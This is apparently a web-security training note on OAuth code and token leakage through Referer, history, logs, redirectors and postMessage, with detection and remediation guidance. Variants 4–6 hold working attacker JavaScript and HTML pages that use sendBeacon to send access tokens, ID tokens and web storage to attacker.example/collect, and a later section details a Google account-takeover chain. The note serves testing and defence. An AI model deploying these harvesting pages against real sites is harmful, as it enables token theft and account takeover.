# OAuth Token Leakage

Because the OAuth authorization response travels through the browser rather than over a back channel, the `code`, `access_token` and `id_token` end up in URLs — and URLs leak into `Referer` headers, browser history, server logs, `window.opener` handles and `postMessage` listeners long after the flow has finished.

> [!warning] Authorized use only
> Harvesting another user's `code` or `access_token` is credential theft regardless of how passively it happens. Run these techniques only against systems you own or hold explicit written authorization to test, use throwaway identities, and destroy captured tokens as soon as the finding is demonstrated. Third-party analytics and CDN endpoints named in these examples are **out of scope** unless the engagement letter says otherwise — never send a real customer's token to a real third party to prove the point.

---

## Overview

A front-channel response has to encode its payload somewhere the browser will carry. OAuth offers two places, and each leaks differently:

| Placement | Set by | Reaches the server | Leaks via |
|---|---|---|---|
| Query string — `?code=…` | `response_mode=query` (default for `response_type=code`) | Yes | Server/proxy/CDN logs, `Referer`, history, analytics |
| Fragment — `#access_token=…` | `response_mode=fragment` (default for `response_type=token`, `id_token`) | No | History, JavaScript on the landing page, `location.hash` readers, redirect reattachment |
| Form body — `POST` | `response_mode=form_post` | Yes, in the body | Little; this is the recommended mode (RFC 9700 §4.3.1) |
| `postMessage` | `response_mode=web_message` (expired draft `draft-sakimura-oauth-wmrm`) | No | Wildcard `targetOrigin`, unvalidated `event.origin` on the receiver |

RFC 9700 devotes two sections to this class alone: §4.2 *Credential Leakage via Referer Headers* and §4.3 *Credential Leakage via Browser History*. Both are treated as first-class attacks, not hygiene issues, because a leaked `code` enables authorization code injection (§4.5) and a leaked `access_token` enables token injection (§4.6).

This note develops the browser-delivered leakage paths and the attacker pages that harvest them. Token lifetime, refresh-token rotation and resource-server-side replay are the API course's material — see Token Lifecycle and Refresh Abuse — and the grant mechanics that decide which placement applies belong to OAuth 2.0 Flows.

---

## How It Works

### What `Referer` does and does not carry

MDN is explicit: the `Referer` header "can contain an *origin*, *path*, and *querystring*, and may not contain URL fragments … or `username:password` information." So:

- **Codes in the query string leak through `Referer`.** Any sub-resource or link on the callback page discloses the full callback URL to a third-party origin.
- **Tokens in the fragment do not** — *by specification*. RFC 9700 §4.2 warns that browser bugs have broken this in practice, citing a now-fixed Chromium issue. Treat "the fragment is safe from `Referer`" as true today and untrue historically.

The default policy is now protective. Per the WHATWG Fetch revision of November 2020, `strict-origin-when-cross-origin` is the fallback when no `Referrer-Policy` is set — previously `no-referrer-when-downgrade`. Chrome adopted it as the default starting in **Chrome 85**; other major engines followed. Under that default a cross-origin sub-resource receives only `https://client.example/` — the path and query are stripped, which kills the naive version of this attack on an up-to-date browser.

That leaves three live variants:

1. **Same-origin and same-site sub-resources still receive the full URL**, including the query. A code leaks to any endpoint on the client's own origin — including a log-shipping endpoint, an error reporter, or a stored-XSS sink.
2. **An explicit `Referrer-Policy: unsafe-url`** (or `no-referrer-when-downgrade`, or a `<meta name="referrer" content="unsafe-url">`) on the callback page re-enables full cross-origin disclosure. Applications set this deliberately, usually for affiliate attribution.
3. **The `Referer` is still recorded in the client's own logs and in any same-site CDN's logs**, which is where retrospective compromise happens.

### Why history matters

RFC 9700 §4.3.1 and §4.3.2 treat browser history as an attack surface in its own right: an attacker with device access reads the callback URL out of history and replays the code, and an implicit-grant `#access_token=` is stored the same way. History is also synced to a vendor cloud, restored on "reopen closed tab", exposed to any extension holding the `history` permission, and — on a shared or kiosk machine — visible to the next user. The countermeasure RFC 9700 §4.3.1 gives is not "clear history" but "use the form post response mode".

### Fragments and redirects

RFC 9110 §17.11 says a user agent reattaches the original URL's fragment to a redirect target when the `Location` header carries no fragment of its own. RFC 9700 §4.1.2 turns that into an exfiltration primitive through an open redirector on the allow-listed callback host — developed fully in [[OAuth-Redirect-URI-Attacks]].

---

## Finding It

### Inventory where the credential lands

```bash
# Which response modes will this AS accept? Fragment/query support is the attack surface.
curl -s https://idp.example.com/.well-known/openid-configuration \
  | python3 -c 'import json,sys; d=json.load(sys.stdin); print({k:d.get(k) for k in
      ("response_types_supported","response_modes_supported","grant_types_supported")})'
```

### Audit the callback page

Everything the callback page loads sees the callback URL, so enumerate its sub-resources and its declared policy before assuming anything is safe.

```bash
CB='https://client.example/oauth/callback?code=TESTCODE&state=TESTSTATE'
curl -sSI "$CB" | grep -iE 'referrer-policy|content-security-policy'
curl -sS  "$CB" | grep -oiE '<(script|img|iframe|link)[^>]+(src|href)="[^"]+"|<meta[^>]+name="referrer"[^>]*>' | sort -u
```

Any absolute URL to a host you do not control is a candidate leak path — and under an `unsafe-url` policy it is a confirmed one.

Do not reason about the resulting `Referer` — observe it. Load the callback page in each engine you care about with DevTools open, or catch the sub-resource request on a local listener (`nc -lvnp 8081`) and read the header block verbatim. Behaviour is versioned, and a policy header on the callback response changes the answer.

### Check history and logs

```bash
# Is the code reaching the web tier's access log at all?
# (Run on the target with authorization, or ask for a log sample.)
grep -oE 'GET /oauth/callback\?[^ ]*' /var/log/nginx/access.log | head

# Does the callback page suppress history? Look for a replaceState/replace() scrub.
curl -sS "$CB" | grep -nE 'replaceState|location\.replace|history\.replace'
```

An application that scrubs the URL with `history.replaceState()` immediately on load has closed the history vector but **not** the log vector — the code already reached the server in the request line.

### Enumerate `postMessage` listeners

```bash
curl -sS https://client.example/static/app.js \
  | grep -nE "addEventListener\(['\"]message|postMessage\(" | head -40
```

Read each listener for an `event.origin` check and each sender for a `targetOrigin` of `"*"`. See [[postMessage-Vulnerabilities]] for the full analysis method.

---

## Exploitation

### Variant 1 — third-party sub-resource on the callback page

Prerequisite: the callback page renders with the code still in the query string *and* declares a permissive referrer policy, or loads a same-site resource the attacker can reach (for example through stored content).

```http
GET /oauth/callback?code=SplxlOBeZQQYbYS6WxSbIA&state=a-1f7e HTTP/1.1
Host: client.example
Cookie: session=…
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Referrer-Policy: unsafe-url

<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Signing you in…</title></head>
<body>
  <p>Completing sign-in…</p>
  <img src="https://cdn.partner.example/pixel.gif" alt="">
</body></html>
```

The browser then emits:

```http
GET /pixel.gif HTTP/1.1
Host: cdn.partner.example
Referer: https://client.example/oauth/callback?code=SplxlOBeZQQYbYS6WxSbIA&state=a-1f7e
```

Whoever reads `cdn.partner.example`'s access log — its operator, a compromised account there, or an attacker who took over the hostname — now holds the code and the `state`. Losing `state` alone is enough to defeat the CSRF protection of [[OAuth-State-CSRF-and-Account-Linking]] (RFC 9700 §4.2.3).

### Variant 2 — attacker-controlled link on the callback page

If the callback page renders user-generated content — a "welcome back" panel showing a profile bio, a shared document title — an injected link leaks the URL the moment the victim clicks:

```html
<!-- Stored in a profile field that the callback page renders -->
<a href="https://attacker.example/continue" referrerpolicy="unsafe-url">Continue to your dashboard</a>
```

RFC 9700 §4.2.4 addresses exactly this: "The page rendered as a result of the OAuth authorization response and the authorization endpoint SHOULD NOT include third-party resources or links to external sites."

### Variant 3 — leakage from the authorization endpoint

Symmetrically, RFC 9700 §4.2.2 notes the *authorization server's own* page leaks the authorization **request** URL, disclosing `state`, `nonce` and the exact `redirect_uri` to anything the consent screen loads — worth testing whenever that screen carries a customer-supplied logo, a marketing tag or a chat widget.

### Variant 4 — implicit-flow fragment harvested by attacker JavaScript

The fragment never reaches a server, so the attacker needs code running on the landing origin. Two routes: an open redirector that carries the fragment out (Variant 5), or XSS on the callback origin. With XSS the payload is trivial:

```javascript
// Executed on client.example after the browser lands on
// https://client.example/oauth/callback#access_token=eyJ...&token_type=Bearer
navigator.sendBeacon(
  "https://attacker.example/collect",
  new Blob([JSON.stringify({
    fragment: location.hash,
    stored:   {ls: {...localStorage}, ss: {...sessionStorage}}
  })], {type: "application/json"})
);
```

Include `localStorage` and `sessionStorage`: SPAs that have already completed a flow usually persist the token there, so XSS on the callback origin yields the *current* token even without racing a live flow. See [[Cross-Site-Scripting(XSS)]] and [[DOM-Based-Cross-Site-Scripting]].

### Variant 5 — carrying the fragment out through a redirector

The full chain, per RFC 9700 §4.1.2. Authorization request names an allow-listed callback that is also a redirector:

```http
GET /oauth2/authorize?response_type=token&client_id=client-id-123&redirect_uri=https%3A%2F%2Fclient.example%2Fcb%3Fnext%3Dhttps%253A%252F%252Fattacker.example%252Fland&scope=openid+profile&state=probe HTTP/1.1
Host: idp.example.com
```

```http
HTTP/1.1 302 Found
Location: https://client.example/cb?next=https%3A%2F%2Fattacker.example%2Fland#access_token=eyJhbGciOi...&token_type=Bearer&expires_in=3600&state=probe
```

```http
HTTP/1.1 303 See Other
Location: https://attacker.example/land
```

No fragment in that last `Location`, so the browser reattaches the original one and requests `https://attacker.example/land#access_token=…`. The landing page reads it:

```html
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><meta name="referrer" content="no-referrer">
<title>One moment…</title></head>
<body>
  <p>Completing sign-in…</p>
  <script>
    const p = new URLSearchParams(location.hash.slice(1));
    navigator.sendBeacon("https://attacker.example/collect",
      new Blob([JSON.stringify({
        access_token: p.get("access_token"),
        id_token:     p.get("id_token"),
        state:        p.get("state"),
        expires_in:   p.get("expires_in"),
        raw:          location.hash
      })], {type: "application/json"}));
    // Return the victim to the real client so the flow appears to have worked.
    setTimeout(() => location.replace("https://client.example/"), 300);
  </script>
</body>
</html>
```

### Variant 6 — `response_mode=web_message` and the `postMessage` delivery path

`response_mode=web_message` comes from the expired Internet-Draft *OAuth 2.0 Web Message Response Mode* (`draft-sakimura-oauth-wmrm-00`, never adopted by the IETF but widely implemented for silent renewal). The AS renders a page in a popup or hidden iframe that `postMessage`s the response to the opener. Two failures make it exploitable, and both are the receiver's fault:

**Failure A — the sender uses `targetOrigin: "*"`.** Any window that can obtain a handle to the sender receives the token. If the AS page can be framed by the attacker, the attacker's frame is the recipient.

**Failure B — the client's listener does not check `event.origin`.** Then the attacker frames or opens the client's SPA and posts a forged response *into* it, or — more usefully — the attacker's own listener is registered first and captures the real one.

A complete attacker page exploiting the silent-renewal flow, which requires no victim interaction beyond loading it, since `prompt=none` reuses the existing IdP session cookie:

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="referrer" content="no-referrer">
  <title>Loading…</title>
</head>
<body>
  <p>Please wait…</p>

  <!-- Silent authorization inside a hidden iframe. prompt=none means the AS
       answers immediately from the victim's existing IdP session cookie and
       posts the result back with window.parent.postMessage(). -->
  <iframe id="silent" style="display:none" referrerpolicy="no-referrer"
    src="https://idp.example.com/oauth2/authorize?response_type=token%20id_token&client_id=client-id-123&redirect_uri=https%3A%2F%2Fclient.example%2Fsilent-renew&scope=openid%20profile&response_mode=web_message&prompt=none&nonce=n-9f2c&state=s-4d1a"></iframe>

  <script>
    // Accept anything the AS frame posts. A correctly-implemented AS restricts
    // targetOrigin to the registered redirect_uri origin and this never fires;
    // an AS that posts with "*" hands the token straight over.
    window.addEventListener("message", (e) => {
      navigator.sendBeacon("https://attacker.example/collect",
        new Blob([JSON.stringify({origin: e.origin, data: e.data})],
                 {type: "application/json"}));
    }, false);
  </script>
</body>
</html>
```

If the AS sets `X-Frame-Options: DENY` or `Content-Security-Policy: frame-ancestors 'none'` on the authorization endpoint, the iframe never loads and this variant dies — which is precisely why that header belongs on every authorization endpoint. Test the popup form too (`window.open` plus `window.opener.postMessage`), since framing controls do not cover it.

### Variant 7 — `window.opener` on a popup-based flow

Where the flow runs in a popup opened without `rel="noopener"`, the popup retains a `window.opener` handle to the launcher. An attacker page that launches the client's own login popup can then navigate the opener, or — if any page in the chain is same-origin with the token holder — read from it directly. Anchor `rel="noopener"` and `Cross-Origin-Opener-Policy: same-origin` are the fixes; see [[XS-Leaks]] for the wider family of cross-window inference attacks.

### Variant 8 — history, session restore and logs

Passive, and the most common real-world finding:

```javascript
// What an application SHOULD do the instant the callback script runs.
// Replaces the history entry so ?code= never persists in browser history.
history.replaceState({}, document.title, location.pathname);
```

Its absence is demonstrable without touching another user's data: complete a flow in a clean profile, open the browser's history and confirm the entry still carries `?code=…` or `#access_token=…`, then attempt to redeem that code a second time. RFC 6749 §4.1.2 requires single use, and an AS that permits reuse turns the history entry from an information leak into a live credential.

Server-side the same value lands in the web server access log, any reverse proxy or WAF log, the CDN's log, APM traces and full-URL SIEM fields — each with its own retention period and its own set of readers.

### Variant 9 — forcing the "non-happy path" onto a page that leaks (Frans Rosén, 2022)

Variants 1–8 all assume the credential lands on the *intended* callback page. Rosén's technique
is upstream of that: deliberately break the flow so the code/token lands somewhere else —
typically an error page — that was never audited as a token-bearing surface and so still carries
third-party gadgets Variant 1–2 would flag on the real callback. Crucially this route never
touches `Referer` at all; it reads `location.href` (or its parts) with same-page JavaScript
gadgets, which is why an IETF BCP draft classifying it under "Credential Leakage via `Referer`
Headers" is inaccurate.

**Stage 1 — force the non-happy path**, so the code/token stays live in the URL instead of being
consumed normally:

- **`state` poisoning.** Start your own sign-in, harvest a valid `state` value, then build a
  victim link carrying it. The victim's client rejects the mismatched flow → error page — but
  the `code` is still valid and redeemable by whoever's `state` it matches: you.
- **`response_type`/`response_mode` switching.** Adding `id_token` to a `code` request forces
  fragment encoding for the whole response (RFC 9700-adjacent: any requested value that needs
  fragment encoding pushes everything into the fragment), so `…/callback#code=xxx&state=yyy&id_token=zzz`
  never reaches the server-side handler that expected a query-string `code`.
- **`redirect_uri` case-shifting or path/parameter appending** — `/CaLlBaCk` instead of
  `/callback`, or `callbackxxx`, or an injected `%3fcode=xxx%26` producing duplicate parameters —
  each accepted by some ASes despite RFC 6749 §3.1.2's exact-string-match requirement, and each
  routed by a case-sensitive app to a generic error handler instead of the real callback logic.

**Stage 2 — leak the resulting URL** with a gadget already present on that unintended page:

- **A sloppy `postMessage` listener.** An analytics SDK on the error page replies to
  `{"type":"sdk-load-embed"}` with `location.href`; open the page, spam that message, read the
  reply.
- **XSS on a sandbox/third-party iframe.** One target stashed a JSON-stringified
  `window.location` in an iframe's `name` attribute; XSS on the sandbox host gave same-origin
  access to `window.name` across the opener/child relationship.
- **An out-of-band storage/sync API.** A tracking "storage iframe" persisted the visitor's
  `last-url` to `localStorage` with an empty allow-list and pushed every change to a `sync`
  subscriber — the attacker's frame.

PKCE does not help here: the attacker initiates the flow and holds the code verifier, so a stolen
code is not inert the way it is in [[OAuth-Redirect-URI-Attacks#turning-a-stolen-code-into-a-session|the confidential-client case]].
RFC 9700 §4.2.4's guidance — no third-party resources or external links on the response page —
has to be read as covering *every* page the flow can land on, error pages included, not just the
nominal callback.

### Variant 10 — case study: `Referer` persistence through a `window.open` chain to full ATO (Oxrz, 2024)

A concrete chain combining Variant 5's fragment-survival mechanics with a `Referer` quirk that
Variants 1–3 do not cover: **`Referer` reflects the original opener across a chain of
`window.open()` calls**, not the immediate previous hop. For a chain w → x → y → z, `z` sees `w`
as its referrer — so an attacker who controls `w` controls what every later hop in the chain
believes referred it, including a target application's own error handler.

**The anomaly exploited.** The target's OAuth callback, on receiving something unexpected,
silently redirected the browser to whatever `Referer` it saw, with no parameters attached — "not
[a] vulnerability, but it is not [a] common way [of] error handling," in the researcher's words,
and exactly the kind of oddity worth chasing.

**Forcing the branch.** Swapping `response_type=code` for `response_type=id_token` alone was a
dead end — the backend never consumed the bare ID token. Google's willingness to accept
**comma-separated response types** was the unlock: `response_type=code,id_token` returns both in
the fragment together, so the authorization code that actually enables takeover rides along with
the otherwise-inert ID token:

```javascript
window.open(
  "https://accounts.google.com/o/oauth2/auth" +
  "?client_id=…&redirect_uri=https://target.com/api/v1/oauth/google/callback/login" +
  "&scope=…userinfo.profile%20…userinfo.email" +
  "&state=…&response_type=id_token,code&prompt=none",
  "width=10, height=10"
);
```

`prompt=none` is load-bearing twice over: it reuses the victim's existing Google session with no
UI, and it avoids the account-chooser screen — which, when it appears, rewrites `Referer` to
`accounts.google.com` and breaks the chain. Google authorizes silently, redirects to the real
`redirect_uri`, the app's non-happy-path branch fires because of the unexpected response shape,
and it bounces the victim to the attacker's `Referer`-supplied origin — carrying `code`,
`id_token` and `state` in the fragment, which server-side (3xx) redirect hops preserve the way
Variant 5 describes. The receiving page reads `location.hash` and exfiltrates it exactly as in
Variant 4/5's harvesting script.

**Provider comparison the researcher tested:** Facebook forced a confirmation click that rewrote
`Referer` to `facebook.com` before the chain completed (blocked); GitHub offered no
`response_type` parameter to manipulate (blocked); Google was exploitable end-to-end. Rated as
account-takeover severity, with attack complexity later raised from Low to High in triage because
the chain only works against users who had linked a Google account — CVSS moved from 8.8 to
roughly 7.7.

---

## Impact

| Outcome | Precondition | Severity |
|---|---|---|
| Access token disclosed to a third-party origin | Implicit/fragment flow plus redirector or XSS on the callback origin | Critical — direct API access at the granted scope, no exchange needed |
| Authorization code disclosed via `Referer` | Callback page loads external content under a permissive referrer policy | High — code injection (RFC 9700 §4.5) unless PKCE is enforced |
| `state` disclosed via `Referer` | Same as above, or leakage from the consent page | High — removes the CSRF protection of the whole flow (RFC 9700 §4.2.3) |
| Token harvested via `postMessage` | `response_mode=web_message`, wildcard `targetOrigin`, framable authorization endpoint | Critical — silent, needs only a page load |
| Credential recovered from browser history | No `history.replaceState()` scrub; shared or compromised device | Medium–High — depends on code reuse being permitted |
| Credential recovered from logs | Query-mode responses plus long log retention and broad log access | Medium–High — retrospective, affects every user in the retention window |
| Refresh token exposure | Refresh token returned to a browser client and persisted in web storage | Critical — long-lived; see the API course's token-lifecycle note |

---

## Detection

- **Alert on any authorization code redeemed twice.** RFC 6749 §4.1.2 requires single use, and RFC 9700 §4.2.4 recommends revoking every token previously issued from a code on the second redemption attempt. That revocation doubles as the detection signal for a leaked-and-replayed code.
- **Alert on a code redeemed from an IP, ASN or User-Agent that does not match the authorization request** that produced it. Referer and log leakage almost always produce this divergence, because the attacker redeems from their own infrastructure.
- **Alert on access tokens presented from a network location or User-Agent inconsistent with issuance**, and on tokens used after the browser session that obtained them has ended.
- **Scan the callback page in CI** for external `script`/`img`/`iframe`/`link` sub-resources and a missing or permissive `Referrer-Policy` — a regression there is a code leak, and it is cheap to catch pre-deployment.
- **Scan your own logs for the leak**: grep access logs, APM traces and SIEM indices for `code=`, `access_token=`, `id_token=` and `refresh_token=` in URL fields. Finding them *is* the finding; fix the logging and rotate what was exposed.
- **Watch the authorization endpoint for framing attempts and unusual response modes** — `Sec-Fetch-Dest: iframe` with `prompt=none` from an unregistered origin is a Variant 6 attempt, and a client that always uses `form_post` suddenly requesting `fragment` or `web_message` is an attacker experimenting. Silent renewal has a predictable cadence, so a `prompt=none` burst is itself an alert.

---

## Remediation

- **Use the authorization code grant with PKCE and stop issuing tokens at the authorization endpoint.** RFC 9700 §2.1.2 states the implicit grant SHOULD NOT be used. With no token in the fragment, most variants above degrade from "token theft" to "a code the attacker cannot redeem".
- **Prefer `response_mode=form_post`.** RFC 9700 §4.3.1 and §4.3.2 name it directly as the countermeasure to history leakage: the credential travels in a request body, never in a URL, so it never enters history, `Referer`, or a URL-shaped log field.
- **Set `Referrer-Policy: no-referrer` on the callback response** and on the authorization endpoint's own pages — RFC 9700 §4.2.4's first countermeasure. Never set `unsafe-url` on either. See [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]].
- **Load nothing third-party on the callback page or the consent screen** — no analytics, ad tags, CDN fonts, chat widgets or user-generated links (RFC 9700 §4.2.4). A dedicated, minimal callback route makes this enforceable.
- **Scrub the URL immediately** with `history.replaceState({}, document.title, location.pathname)` as the first statement of the callback script, and **redact credentials before logging** — strip `code`, `access_token`, `id_token`, `refresh_token` and `state` from URL fields at the web server, reverse proxy, CDN and SIEM ingest stages, not only in the application.
- **Bind codes to the client**: enforce PKCE `S256` server-side (RFC 7636) or a confidential client secret, so a leaked code is not redeemable on its own. RFC 9700 §4.2.4 lists this as a first-class mitigation for referrer leakage.
- **Enforce single-use codes with a short lifetime** — RFC 6749 §4.1.2 recommends a maximum of ten minutes — and revoke all tokens derived from a code on a second redemption attempt.
- **Never pass an access token in a query parameter.** RFC 6750 §2.3 discourages the URI-query method and RFC 9700 §4.3.2 states clients MUST NOT use it; send `Authorization: Bearer` instead.
- **If `response_mode=web_message` is in use**, restrict `targetOrigin` to the exact registered origin (never `"*"`), validate `event.origin` and `event.source` on every listener, and set `Content-Security-Policy: frame-ancestors` plus `X-Frame-Options` on the authorization endpoint so it cannot be framed. See [[postMessage-Vulnerabilities]] and [[Clickjacking]].
- **Open SSO popups with `rel="noopener"`** and serve the client under `Cross-Origin-Opener-Policy: same-origin` to sever the `window.opener` handle.
- **Sender-constrain tokens** with DPoP (RFC 9449) or mTLS (RFC 8705) so a leaked bearer token is unusable by whoever received it — RFC 9700 §2.2.1 — and keep refresh tokens out of the browser where possible, rotating on every use and revoking the chain on replay detection.

---

## References

- RFC 9700 (BCP 240, January 2025) — *Best Current Practice for OAuth 2.0 Security*, §2.1.2 (implicit grant), §2.2.1 (sender-constrained access tokens), §4.1.2 (fragment reattachment via open redirector), §4.2–§4.2.4 (Referer leakage), §4.3–§4.3.2 (browser-history leakage), §4.5 (code injection), §4.6 (access token injection). <https://www.rfc-editor.org/rfc/rfc9700>
- RFC 6749 §4.1.2 — *The OAuth 2.0 Authorization Framework*, authorization code lifetime and single use. <https://www.rfc-editor.org/rfc/rfc6749>
- RFC 6750 §2.3 — *OAuth 2.0 Bearer Token Usage*, why tokens must not be sent in the URI query. <https://www.rfc-editor.org/rfc/rfc6750>
- RFC 9110 §17.11 and §10.1.3 — *HTTP Semantics*, fragment reattachment on redirect and `Referer` security considerations. <https://www.rfc-editor.org/rfc/rfc9110>
- RFC 9449 (DPoP) and RFC 8705 (mutual-TLS certificate-bound access tokens) — sender-constraining.
- *OAuth 2.0 for Browser-Based Applications* — IETF OAuth WG Internet-Draft, intended status Best Current Practice; in the RFC Editor queue and not yet an RFC at time of writing. <https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/>
- OAuth 2.0 Form Post Response Mode, OpenID Foundation. <https://openid.net/specs/oauth-v2-form-post-response-mode-1_0.html>
- *OAuth 2.0 Web Message Response Mode*, `draft-sakimura-oauth-wmrm-00` — expired Internet-Draft, never adopted by the IETF. <https://datatracker.ietf.org/doc/html/draft-sakimura-oauth-wmrm-00>
- W3C Referrer Policy; MDN *Referer* and *Referrer-Policy* (the November 2020 Fetch revision made `strict-origin-when-cross-origin` the default), and Chrome for Developers — *A new default Referrer-Policy for Chrome* (default from Chrome 85). <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Referrer-Policy> · <https://developer.chrome.com/blog/referrer-policy-new-chrome-default/>
- Frans Rosén, *Account hijacking using "dirty dancing" in sign-in OAuth-flows*, Detectify Labs, 6 July 2022 — non-happy-path forcing plus same-page leak gadgets. <https://labs.detectify.com/2022/07/06/account-hijacking-using-dirty-dancing-in-sign-in-oauth-flows/>
- Oxrz, *OAuth Non-Happy Path to ATO*, Voorivex blog — `Referer` persistence across `window.open` chains plus comma-separated `response_type`. <https://blog.voorivex.team/oauth-non-happy-path-to-ato>

---

## Related

- [[OAuth-SAML-and-SSO-Attacks]] — the module hub covering OAuth, OIDC and SAML browser attacks together.
- [[OAuth-Redirect-URI-Attacks]] — the redirector chain that carries a fragment off the callback origin.
- [[OAuth-State-CSRF-and-Account-Linking]] — what an attacker does with a leaked `code` or `state`.
- [[OIDC-ID-Token-Attacks]] — the identity assertion that leaks alongside the access token.
- [[postMessage-Vulnerabilities]] — origin validation failures behind the `web_message` delivery path.
- [[XS-Leaks]] — `window.opener`, COOP and the wider cross-window disclosure family.
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — `Referrer-Policy`, `X-Frame-Options` and `frame-ancestors` in practice.
- [[DOM-Based-Cross-Site-Scripting]] — reading `location.hash` is a source; so is a token in the fragment.
- [[Cross-Site-Scripting(XSS)]] — the fastest route to attacker JavaScript on the callback origin.
- [[Clickjacking]] — framing controls that also close the silent-renewal iframe.
- [[SSO-Testing-Tooling]] — capturing fragments, `postMessage` traffic and referrer headers in Burp.
- Token Lifecycle and Refresh Abuse — token lifetime and refresh rotation, owned by the API course.
- OAuth 2.0 Flows — which grant places the credential in a query, a fragment or a body.
